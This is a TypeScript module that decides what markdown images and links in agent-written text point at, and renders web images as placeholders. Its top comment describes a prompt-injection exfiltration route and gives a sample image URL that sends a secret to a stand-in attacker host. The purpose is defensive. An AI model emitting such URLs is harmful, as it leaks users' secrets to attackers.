import { isExternalHref } from '@lines/shared';

/**
 * What a markdown image points at, decided without loading it.
 *
 * An image is fetched the moment it renders, with nobody clicking anything. In
 * text an agent wrote — or a collaborator, or a README in a cloned repo — that
 * makes `![x](https://evil.example/?q=<secret>)` an exfiltration channel: a
 * prompt-injected agent only has to *write* the URL and the browser delivers it.
 * A link waits for a click, so links are left alone; `Markdown` renders an image
 * from the web as a placeholder instead, and this says what clicking it may open.
 *
 * Only a `path` is ever loaded, as a small preview: it is a file on the machine, read
 * through the bridge, and no other host hears of it. No `url` is. `data:` and `blob:` would
 * be (they fetch nothing), but react-markdown's default `urlTransform` empties
 * every scheme except http(s), irc(s), mailto and xmpp before a renderer sees
 * it. A same-origin URL gets no exemption either: it is still a request nobody
 * asked for, and this origin's `/download` is a 100 MB installer.
 *
 * Pure, so the server's runner can test it (server/src/markdownImage.test.ts).
 */
export type MarkdownImageTarget =
  /** http(s), absolute or protocol-relative: opened in a new tab, its host shown up front. */
  | { kind: 'url'; href: string; host: string }
  /** No scheme and no `//`: a file path — usually a screenshot the agent saved — for a file chip and its preview. */
  | { kind: 'path'; path: string }
  /** Empty (a scheme react-markdown stripped), or a scheme no image is served over. */
  | { kind: 'none' };

export function markdownImageTarget(src: string | undefined, base: string): MarkdownImageTarget {
  const value = src?.trim() ?? '';
  if (!value) return { kind: 'none' };
  // `//host/x.png` has no scheme of its own, but it is not a path: it takes the
  // page's scheme and fetches from `host`. isExternalHref already says so.
  if (isExternalHref(value)) {
    let url: URL;
    try {
      url = new URL(value, base);
    } catch {
      return { kind: 'none' };
    }
    if (url.protocol !== 'http:' && url.protocol !== 'https:') return { kind: 'none' };
    return { kind: 'url', href: url.href, host: url.host };
  }
  // A query or fragment means nothing to a file on disk, and the destination
  // arrives percent-encoded (`<my shot.png>` becomes `my%20shot.png`).
  const path = value.replace(/[?#].*$/, '');
  if (!path) return { kind: 'none' };
  try {
    return { kind: 'path', path: decodeURIComponent(path) };
  } catch {
    return { kind: 'path', path };
  }
}

/**
 * A link's address before react-markdown sees it, which empties every scheme it does not
 * know: what was clicked then went nowhere, and reloaded the app. Agents write files as
 * `file:///tmp/clip.mp4`, and `README.md:12` reads as a scheme too. Null: leave it as it is.
 */
export function markdownFileUrl(url: string): string | null {
  // Another host's share is no file on this machine.
  const file = url.match(/^(?:file|sandbox):(?:\/\/(?:localhost)?)?(\/(?!\/).*)$/i);
  if (file) return file[1];
  return /^[\w-][\w.-]*\.\w+:\d+(?::\d+)?$/.test(url) ? `./${url}` : null;
}

/**
 * The session a markdown link points at (`/session/<id>`, the app's own route), or
 * null. Agents write these to name another session; `Markdown` shows a live pill.
 */
export function markdownLinkSession(href: string | undefined): string | null {
  const id = href?.trim().match(/^\/session\/([^/?#]+)\/?$/)?.[1];
  if (!id) return null;
  try {
    return decodeURIComponent(id);
  } catch {
    return null;
  }
}

/**
 * The file a markdown link points at, or null for anything that is not a path
 * (a URL, an in-page `#anchor`, an empty href).
 *
 * Agents link files as `[name](/abs/path.html)` or `[name](src/x.ts#L12)`. Left
 * as a plain `<a>`, that href resolves against the page — the desktop window
 * navigated to `https://run.heylines.com/Users/…/file.html` and reloaded the
 * whole app on the click. These open the file preview instead, with a GitHub
 * style `#L12` / `#L12C3` fragment carried over as the preview's `:line:col`.
 */
export function markdownLinkPath(href: string | undefined): string | null {
  const value = href?.trim() ?? '';
  if (!value || value.startsWith('#') || isExternalHref(value)) return null;
  const target = markdownImageTarget(value, 'about:blank');
  if (target.kind !== 'path') return null;
  const at = value.match(/#L(\d+)(?:C(\d+))?(?:-L?\d+)?$/);
  if (!at) return target.path;
  return at[2] ? `${target.path}:${at[1]}:${at[2]}` : `${target.path}:${at[1]}`;
}
